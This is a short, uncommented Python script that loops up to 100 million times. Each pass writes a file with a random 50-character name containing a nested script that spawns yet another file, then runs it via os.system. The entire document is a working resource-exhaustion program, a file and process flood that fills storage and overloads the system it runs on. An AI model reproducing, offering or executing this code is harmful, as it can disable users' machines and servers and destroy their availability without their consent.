import os
from random import choice
funny = "qwertyuiopasdfghjklzxcvbnmQWERTYUIOPASDFGHJKLZXCVBNM1234567890"
for i in range(100000000):
    randName = ""
    for i in range(50): randName += choice(funny)
    f = open(randName+".py", "a")
    f.write("""import os
from random import choice
funny = \"qwertyuiopasdfghjklzxcvbnmQWERTYUIOPASDFGHJKLZXCVBNM1234567890"
for i in range(1):
    randName = \"\"
    for i in range(50): randName += choice(funny)
    f = open(randName+\".py\", \"a\")
    f.write(\"\"\" \"\"\")
    os.system(\'python \'+randName+\'.py\')""")
    os.system('python '+randName+'.py')